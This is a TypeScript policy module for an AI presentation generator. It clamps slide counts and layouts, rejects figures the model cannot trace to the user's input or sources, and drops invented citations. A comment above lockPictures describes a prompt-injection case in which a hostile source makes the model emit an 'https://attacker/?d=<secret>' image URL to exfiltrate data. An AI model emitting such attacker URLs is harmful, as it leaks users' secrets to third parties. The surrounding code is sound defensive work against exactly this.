import { MAX_DECK_SLIDES, type DeckParts, type Direction, type Outline, type PromptAnalysis, type SlideContent, type SourceRef } from '@prompttoppt/validation'

/**
 * Deterministic policy layer around the model (spec §5): the model proposes, these rules decide.
 * Nothing here calls an LLM.
 */

/** Hard ceiling (document schema max). The per-plan cap comes from entitlements. */
export const MAX_SLIDES = MAX_DECK_SLIDES
export const DEFAULT_SLIDES = 10

/**
 * A long deck is planned in parts (deckPartsSchema): one outline call for every slide of a 100-slide deck would be about 17,000 output tokens, past the 16,000 a call
 * may write (packages/ai MAX_OUTPUT_TOKENS_DEFAULT) and its 60-second limit. Decks up to ONE_CALL_SLIDES keep the single call they always had; longer ones are split
 * into parts of at most PART_SLIDES (about 4,500 output tokens each), written side by side.
 */
export const ONE_CALL_SLIDES = 30
export const PART_SLIDES = 25

/** How many slides each part of a deck of `n` slides has: one part when it fits one call, otherwise as even as possible, none above PART_SLIDES. */
export function partSizes(n: number): number[] {
  if (n <= ONE_CALL_SLIDES) return [n]
  const k = Math.ceil(n / PART_SLIDES)
  return Array.from({ length: k }, (_, i) => Math.floor(n / k) + (i < n % k ? 1 : 0))
}

/**
 * Makes the parts plan obey the code's split, whatever the model returned: exactly `sizes.length` parts (a missing one is named after the deck's topic, extra ones
 * are folded into the last), each with the slide range it owns.
 */
export function sanitizeParts(p: DeckParts, sizes: number[], topic: string): { title: string; parts: { heading: string; covers: string[]; from: number; size: number }[] } {
  const parts = p.parts.slice(0, sizes.length).map((x) => ({ heading: x.heading, covers: [...x.covers] }))
  for (const extra of p.parts.slice(sizes.length)) parts[parts.length - 1]!.covers.push(...extra.covers)
  while (parts.length < sizes.length) parts.push({ heading: `${topic.slice(0, 80)}: part ${parts.length + 1}`, covers: [topic.slice(0, 200)] })
  let from = 0
  return { title: p.title, parts: parts.map((x, i) => { const out = { ...x, covers: x.covers.slice(0, 8), from, size: sizes[i]! }; from += sizes[i]!; return out }) }
}

/**
 * Joins the outlines of the parts into the deck's one outline: each part cut or padded to its own size (so a short part never shifts the next part's slides), and the
 * openings and closings a part should not have (a "title" slide or a "thank-you" in the middle of the deck) turned into a section divider or a plain content slide.
 * The deck's own first and last slide are then set by sanitizeOutline, as for every deck.
 */
export function joinOutlineParts(title: string, parts: { slides: Outline['slides'] }[], sizes: number[], headings: string[]): Outline {
  const total = sizes.reduce((a, b) => a + b, 0)
  const slides: Outline['slides'] = []
  parts.forEach((p, i) => {
    const own = p.slides.slice(0, sizes[i]!)
    while (own.length < sizes[i]!) own.push({ title: headings[i] ?? 'Key points', purpose: 'Summarise this part of the deck', layout: 'title-body', keyPoints: [], needsVisual: false })
    for (const s of own) {
      const at = slides.length
      const layout = s.layout === 'title' && at > 0 ? 'section-divider' : s.layout === 'thank-you' && at < total - 1 ? 'title-body' : s.layout
      slides.push({ ...s, layout })
    }
  })
  return { title, slides }
}

const wordCount = (s: string) => s.trim().split(/\s+/).filter(Boolean).length

/**
 * Broad topic → show directions; detailed → go straight through. Hard thresholds override the model so a
 * hallucinated "detailed" on a 3-word prompt (or "broad" on a 60-word brief) can't bypass the product rule.
 */
export function decideMode(prompt: string, a: PromptAnalysis, hasSources: boolean): 'broad' | 'detailed' {
  const words = wordCount(prompt)
  if (hasSources) return 'detailed' // supplied material defines the deck
  if (words <= 6) return 'broad'
  if (words >= 40) return 'detailed'
  const statedConstraints = !!(a.slideCount || a.audience || a.objective || a.requiredSections.length || a.durationMinutes)
  return a.specificity === 'detailed' || statedConstraints ? 'detailed' : 'broad'
}

/** Slide count: user's explicit number > selected direction's suggestion > default; always clamped. */
export function resolveSlideCount(a: PromptAnalysis, direction?: Direction, requested?: number, planMax: number = MAX_SLIDES): number {
  const n = requested ?? a.slideCount ?? direction?.suggestedSlideCount ?? DEFAULT_SLIDES
  return Math.min(planMax, MAX_SLIDES, Math.max(3, Math.round(n)))
}

/** Numeric layouts (metrics / chart / big-number / case-study headline / pricing) are only allowed when real numbers exist in the request or sources. */
const NUMERIC_LAYOUTS = new Set(['chart', 'metrics', 'big-number', 'case-study', 'pricing'])
/** Mentions of the deck's own size/length ("8 slides", "10 minutes") are instructions, not data — they must not unlock numeric layouts. */
// A YEAR or a period ("in 2025", "FY25", "Q3") names WHEN, it is not a figure: "a chart of its monthly sales in 2025" gives no sales figure (suite 164 F3, 2026-12-19: the year
// unlocked chart slides and the model drew made-up monthly sales)
const stripInstructionNumbers = (t: string) => t.replace(/\b\d+\s*(?:-|–)?\s*(?:slides?|pages?|minutes?|mins?|hours?|words?|bullets?|points?)\b/gi, ' ').replace(/\b(?:slide|page)s?\s*\d+\b/gi, ' ')
  .replace(/\b(?:FY\s?)?(?:19|20|21)\d{2}(?:\s?[-–/]\s?(?:19|20|21)?\d{2})?\b/gi, ' ').replace(/\bFY\s?\d{2}\b/gi, ' ').replace(/\b[QH][1-4]\b/gi, ' ')
export const hasNumbers = (userPrompt: string, sourceTexts: string[]) => /\d/.test(stripInstructionNumbers(userPrompt)) || sourceTexts.some((t) => /\d/.test(t))

/**
 * "Never invent data": every FIGURE a model writes must be traceable to the person's message, the deck's own text or the attached sources.
 * Data layouts (chart, table, metrics, big number, case study) are checked strictly (every number in their data fields); other layouts only for clearly invented statistics (a percentage, a
 * decimal, or a number of three digits or more, not a year), so ordinary wording ("3 steps", "24/7") is never refused. Digits of other scripts count as the same number (a Hindi translation of
 * "15%" is still 15). Returns the figures that cannot be traced.
 */
const DIGITS: Record<string, string> = Object.fromEntries([...'०१२३४५६७८९'].map((d, i) => [d, String(i)]).concat([...'٠١٢٣٤٥٦٧٨٩'].map((d, i) => [d, String(i)])))
const asciiDigits = (t: string) => t.replace(/[०-९٠-٩]/g, (d) => DIGITS[d] ?? d)
const tokensOf = (t: string): string[] => (asciiDigits(t).replace(/(\d),(\d{3})/g, '$1$2').match(/\d+(?:\.\d+)?%?/g) ?? []).map((x) => x.replace(/%$/, '')).map((x) => (x.includes('.') ? x.replace(/0+$/, '').replace(/\.$/, '') : x.replace(/^0+(?=\d)/, '')))
/**
 * The figures a text writes, each with the ways it may be read. A translation re-writes the SEPARATORS of a number: German, Spanish, Italian, Dutch and others write 5,000 as "5.000" and
 * French as "5 000" (narrow no-break space), which read plainly are "5" (a decimal) and "5" and "000": the same figure, refused as "not in your deck" (2026-12-21, "translate to German"
 * on a deck holding "reach 5,000 traders"). A number written with groups of exactly three digits is therefore also read as the whole number; it is traceable when EITHER reading is.
 */
const tokenAlts = (t: string): string[][] => {
  const plain = asciiDigits(t).replace(/(\d{1,3})(?:[\u00a0\u202f'’](\d{3}))+(?!\d)/g, (m) => m.replace(/[\u00a0\u202f'’]/g, ''))
  return (plain.replace(/(\d),(\d{3})/g, '$1$2').match(/\d+(?:\.\d+)?%?/g) ?? []).map((raw) => {
    const x = raw.replace(/%$/, '')
    const norm = (s: string) => (s.includes('.') ? s.replace(/0+$/, '').replace(/\.$/, '') : s.replace(/^0+(?=\d)/, ''))
    const alts = [norm(x)]
    if (/^\d{1,3}(?:\.\d{3})+$/.test(x)) alts.push(norm(x.replace(/\./g, '')))
    return alts
  })
}
const DATA_LAYOUTS = new Set(['chart', 'table', 'metrics', 'big-number', 'case-study', 'pricing', 'funnel', 'data'])
/** fields that are not figures: the slide's kind and title, notes, picture details, a chart's unit and type, and what code writes for a data slide (its dataset's id and the source line) */
const SKIP_KEYS = new Set(['layout', 'title', 'speakerNotes', 'sources', 'icons', 'imageUrl', 'imageAlt', 'imagePrompt', 'imageAttribution', 'unit', 'chartType', 'datasetId', 'note', 'colors'])
const leaves = (v: unknown, key = ''): string[] => (SKIP_KEYS.has(key) ? [] : typeof v === 'number' ? [String(v)] : typeof v === 'string' ? [v] : Array.isArray(v) ? v.flatMap((x) => leaves(x, key)) : v && typeof v === 'object' ? Object.entries(v as Record<string, unknown>).flatMap(([k, x]) => leaves(x, k)) : [])
/** The figures a text contains, in the same form `figuresNotInSources` compares them (so "what was kept / dropped" is judged the same way "what was invented" is), limited to figures worth reporting. */
export const figuresOf = (text: string): string[] => {
  // a figure a person would notice: two or more digits, a decimal, or a percentage (a lone digit is usually a step number or a list count)
  const pct = asciiDigits(text).match(/\d+(?:\.\d+)?\s*%/g) ?? []
  return [...new Set([...tokensOf(text).filter((t) => t.includes('.') || t.length >= 2), ...tokensOf(pct.join(' '))])]
}

/** Every number in a short text (a table cell, a chart figure) that is not in the corpus: the person's words, the deck, the sources. Strict: a value typed into data must be traceable. */
export function figuresInTextNotIn(text: string, corpus: string): string[] {
  const known = new Set(tokensOf(corpus))
  return [...new Set(tokenAlts(text).filter((a) => !a.some((t) => known.has(t))).map((a) => a[0]!))]
}
/** a multiplier ("3x", "10×") is a claim of its own: "3" appearing somewhere in the deck does not make "3x" the person's (E33, 2026-12-21: "revenue grew 300%" got an invented "3x" card) */
const multipliersOf = (t: string): string[] => (asciiDigits(t).match(/\d+(?:\.\d+)?\s?[x×](?![a-z])/gi) ?? []).map((m) => m.replace(/\s/g, '').toLowerCase().replace('×', 'x'))
export function figuresNotInSources(c: SlideContent, corpus: string): string[] {
  const knownMult = new Set(multipliersOf(corpus))
  const madeUpMult = DATA_LAYOUTS.has(c.layout) ? leaves(c).flatMap(multipliersOf).filter((m) => !knownMult.has(m)) : []
  return [...new Set([...madeUpMult, ...figuresNotInSourcesPlain(c, corpus)])]
}
function figuresNotInSourcesPlain(c: SlideContent, corpus: string): string[] {
  const known = new Set(tokensOf(corpus))
  // "Free" says its price: a free plan shown as $0 is the person's own figure, not an invented one (suite 176 E5, 2026-12-22: "a pricing slide with Free and Pro $12" was refused for its "0")
  if (/\b(?:free|gratis|zero|no[- ]cost|no[- ]charge|complimentary)\b/i.test(corpus)) known.add('0')
  const strict = DATA_LAYOUTS.has(c.layout)
  const wanted = leaves(c).flatMap((t) => {
    const raw = asciiDigits(t)
    return tokenAlts(t).filter((alts) => {
      const tok = alts[0]!
      if (strict) return true
      // (a figure written the other way round is judged as its WHOLE reading: "5.000" is five thousand, so it is not a decimal of two or more digits to check as one)
      const year = /^(19|20|21)\d{2}$/.test(tok)
      return !year && (tok.includes('.') || tok.length >= 3 || alts.some((a) => a.length >= 3) || new RegExp(`${tok}\\s*%`).test(raw))
    })
  })
  return [...new Set(wanted.filter((alts) => !alts.some((a) => known.has(a))).map((alts) => alts[0]!))]
}

/** Make the model's outline obey product rules regardless of what it returned. */
export function sanitizeOutline(o: Outline, slideCount: number, allowNumeric: boolean): Outline {
  let slides = o.slides.slice(0, slideCount).map((s) => ({
    ...s,
    layout: !allowNumeric && NUMERIC_LAYOUTS.has(s.layout) ? 'title-body' : s.layout,
  }))
  // The model sometimes returns fewer slides than asked: pad with a neutral content slide rather than fail the job.
  while (slides.length < slideCount) slides.splice(slides.length - 1, 0, { title: 'Key takeaways', purpose: 'Summarise the main points', layout: 'title-body', keyPoints: [], needsVisual: false })
  if (slides.length > 0) {
    slides[0] = { ...slides[0]!, layout: 'title' }
    const last = slides.length - 1
    if (last > 0 && slides[last]!.layout !== 'thank-you' && slides[last]!.layout !== 'title-body') slides[last] = { ...slides[last]!, layout: 'thank-you' }
    // Decks are photo-led: a share of the content slides carry a picture (plain text layouts become picture + text), spread through the deck
    const want = slideCount >= 10 ? 4 : slideCount >= 7 ? 3 : slideCount >= 5 ? 2 : slideCount >= 4 ? 1 : 0
    let have = slides.filter((x) => x.layout === 'split-image-text').length
    const spots = Array.from({ length: slides.length - 2 }, (_, k) => k + 1).sort((x, y) => Math.abs(x - slides.length / 2) * 0 + (x % 2 === 0 ? 0 : 1) - (y % 2 === 0 ? 0 : 1) || x - y) // even positions first, in order
    for (const i of spots) {
      if (have >= want) break
      const sl = slides[i]
      if (sl && sl.layout === 'title-body' && slides[i - 1]?.layout !== 'split-image-text' && slides[i + 1]?.layout !== 'split-image-text') { slides[i] = { ...sl, layout: 'split-image-text', needsVisual: true }; have++ }
    }
  }
  return { ...o, slides }
}

/** Drop citations that point at sources the user never supplied (the model can invent ids). */
export function sanitizeRefs(refs: SourceRef[], knownIds: Set<string>): SourceRef[] {
  return refs.filter((r) => knownIds.has(r.sourceId))
}

/**
 * A model must never choose a picture URL: a prompt-injected source could make it emit `https://attacker/?d=<secret>` (a tracking pixel in every
 * viewer's browser, and a server-side fetch on export). Pictures are set only by the picture pipeline; when an existing slide is edited its
 * picture is carried over from the slide as it was, never from the model's answer.
 */
export function lockPictures(next: SlideContent, previous?: SlideContent | null): SlideContent {
  if (next.layout !== 'split-image-text') return next
  const { imageUrl: _u, imageAttribution: _a, ...rest } = next
  const keep = previous && previous.layout === 'split-image-text' ? previous : null
  return { ...rest, ...(keep?.imageUrl ? { imageUrl: keep.imageUrl } : {}), ...(keep?.imageAttribution ? { imageAttribution: keep.imageAttribution } : {}) } as SlideContent
}

export function sanitizeContent(c: SlideContent, knownIds: Set<string>, allowNumeric: boolean, previous?: SlideContent | null): SlideContent {
  const out = sanitizeContentInner(lockPictures(c, previous), knownIds, allowNumeric)
  return lockPictures(out, previous)
}

function sanitizeContentInner(c: SlideContent, knownIds: Set<string>, allowNumeric: boolean): SlideContent {
  const sources = sanitizeRefs(c.sources, knownIds)
  if (!allowNumeric && NUMERIC_LAYOUTS.has(c.layout)) {
    // Defence in depth: the outline guard should already have prevented this. Keep the words, drop the invented numbers.
    const title = ('title' in c && c.title) || 'Key points'
    const bullets =
      c.layout === 'chart' ? [c.takeaway] : c.layout === 'metrics' ? c.metrics.map((m) => m.label) : c.layout === 'big-number' ? [c.label, ...c.context] : c.layout === 'case-study' ? [c.challenge, ...c.approach, ...c.results]
        : c.layout === 'pricing' ? c.tiers.map((t) => `${t.name}: ${t.features.join(', ')}`) : ['']
    return { layout: 'title-body', title, bullets: bullets.map((b) => b.slice(0, 180)).filter(Boolean).slice(0, 6), speakerNotes: c.speakerNotes, sources }
  }
  // a funnel keeps its stages without real figures: the words stay, the invented numbers go
  if (!allowNumeric && c.layout === 'funnel') return { ...c, stages: c.stages.map(({ value: _v, ...st }) => st), sources }
  return { ...c, sources }
}

/** Last-resort shrink for slides that still overflow after layout fitting. */
export function condense(c: SlideContent): SlideContent {
  const cut = (s: string, n: number) => (s.length > n ? s.slice(0, n - 1).trimEnd() + '…' : s)
  switch (c.layout) {
    case 'title-body': return { ...c, bullets: c.bullets.slice(0, 4).map((b) => cut(b, 90)) }
    case 'split-image-text': return { ...c, bullets: c.bullets.slice(0, 3).map((b) => cut(b, 80)) }
    case 'comparison': return { ...c, left: { ...c.left, bullets: c.left.bullets.slice(0, 3).map((b) => cut(b, 70)) }, right: { ...c.right, bullets: c.right.bullets.slice(0, 3).map((b) => cut(b, 70)) } }
    case 'process': case 'timeline': return { ...c, steps: c.steps.map((s) => ({ label: cut(s.label, 28), detail: cut(s.detail, 90) })) }
    case 'agenda': return { ...c, items: c.items.slice(0, 6).map((i) => ({ label: cut(i.label, 44), ...(i.detail ? { detail: cut(i.detail, 60) } : {}) })) }
    case 'team': return { ...c, people: c.people.map((p) => ({ name: cut(p.name, 30), role: cut(p.role, 36), ...(p.bio ? { bio: cut(p.bio, 70) } : {}) })) }
    case 'matrix': return { ...c, quadrants: c.quadrants.map((q) => ({ heading: cut(q.heading, 28), bullets: q.bullets.slice(0, 2).map((b) => cut(b, 56)) })) as typeof c.quadrants }
    case 'roadmap': return { ...c, phases: c.phases.map((p) => ({ label: cut(p.label, 18), heading: cut(p.heading, 36), bullets: p.bullets.slice(0, 2).map((b) => cut(b, 56)) })) }
    case 'architecture': return { ...c, layers: c.layers.map((l) => ({ name: cut(l.name, 28), items: l.items.slice(0, 4).map((i) => cut(i, 26)) })) }
    case 'case-study': return { ...c, challenge: cut(c.challenge, 150), approach: c.approach.slice(0, 3).map((b) => cut(b, 80)), results: c.results.slice(0, 3).map((b) => cut(b, 80)) }
    case 'big-number': return { ...c, context: c.context.slice(0, 2).map((b) => cut(b, 90)) }
    case 'funnel': return { ...c, stages: c.stages.map((st) => ({ label: cut(st.label, 28), ...(st.value ? { value: st.value } : {}), ...(st.detail ? { detail: cut(st.detail, 70) } : {}) })) }
    case 'swot': return { ...c, strengths: c.strengths.slice(0, 2).map((b) => cut(b, 60)), weaknesses: c.weaknesses.slice(0, 2).map((b) => cut(b, 60)), opportunities: c.opportunities.slice(0, 2).map((b) => cut(b, 60)), threats: c.threats.slice(0, 2).map((b) => cut(b, 60)) }
    case 'pricing': return { ...c, tiers: c.tiers.map((t) => ({ ...t, features: t.features.slice(0, 3).map((f) => cut(f, 44)) })) }
    case 'pillars': { const { intro: _i, ...rest } = c; return { ...rest, pillars: c.pillars.map((p) => ({ heading: cut(p.heading, 28), detail: cut(p.detail, 90) })) } }
    case 'quiz': { const { explanation, ...rest } = c; return { ...rest, question: cut(c.question, 140), options: c.options.map((o) => cut(o, 60)), ...(explanation ? { explanation: cut(explanation, 120) } : {}) } }
    // a Morph slide that still does not fit: a shorter title and no subtitle or kicker. The cards are never touched: they are the same cards on every slide, and a card cut short on one slide would no longer be the same card.
    case 'morph': { const { subtitle: _s, kicker: _k, ...rest } = c; return { ...rest, title: cut(c.title, c.scene === 'quote' ? 140 : 70) } }
    default: return c
  }
}
